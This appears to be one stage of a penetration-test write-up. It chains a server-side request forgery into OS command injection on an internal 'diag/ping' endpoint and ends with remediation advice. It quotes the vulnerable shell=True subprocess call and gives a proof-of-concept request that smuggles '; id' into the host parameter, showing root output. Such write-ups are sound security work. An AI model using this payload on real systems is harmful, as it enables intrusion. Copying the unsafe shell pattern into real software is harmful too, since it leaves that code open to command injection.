# 05 — SSRF → Remote Code Execution

**Endpoint (internal):** `GET /internal/diag/ping?host=`
**Reached via:** the SSRF from stage 4
**OWASP:** A03 Injection (OS command injection)
**Severity:** Critical — **CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H (9.9)**

## Cause
The internal diagnostics endpoint builds a shell command from its `host`
parameter (`services/metadata/app.py`, `diag_ping()`):
```python
out = subprocess.run(f"ping -c 1 -W 1 {host}", shell=True, ...)
```
`shell=True` with unsanitised input means any shell metacharacter in `host`
executes additional commands. The endpoint is internal-only, but stage 4 already
gave us a way to send it requests.

## Proof of concept
Chained through the SSRF — the injected command sits in the `host` query value:
```
POST /api/avatar/preview
{"url": "http://metadata:8000/internal/diag/ping?host=127.0.0.1%3B%20id"}
      (host = "127.0.0.1; id")
→ body: ... uid=0(root) gid=0(root) groups=0(root)
```
Commands run as **root** on the internal container.

## Impact
Arbitrary code execution on an internal service, reached end-to-end from an
unauthenticated starting point. From here the attacker controls the host and can
pivot further into the internal network.

## Remediation
Never pass user input to a shell. Resolve/validate the host and call the binary
with an argument list (`subprocess.run(["ping","-c","1",host], shell=False)`), or
use a native library. Treat "internal" endpoints as fully attacker-reachable.

Run it: `python stage05_rce.py`
